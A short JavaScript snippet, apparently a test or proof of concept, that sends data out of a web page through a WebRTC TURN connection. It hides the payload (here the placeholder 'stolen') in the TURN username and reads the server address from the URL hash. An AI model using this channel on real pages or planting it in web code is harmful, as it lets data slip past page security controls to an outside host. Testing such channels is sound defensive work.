// Sends data out through WebRTC: the username of a TURN server reached over TCP (the address is in the hash).
const pc = new RTCPeerConnection({
  iceServers: [{ urls: `turn:${new URL(import.meta.url).hash.slice(1)}?transport=tcp`, username: "stolen", credential: "x" }],
});
pc.createDataChannel("x");
pc.createOffer().then((o) => pc.setLocalDescription(o));
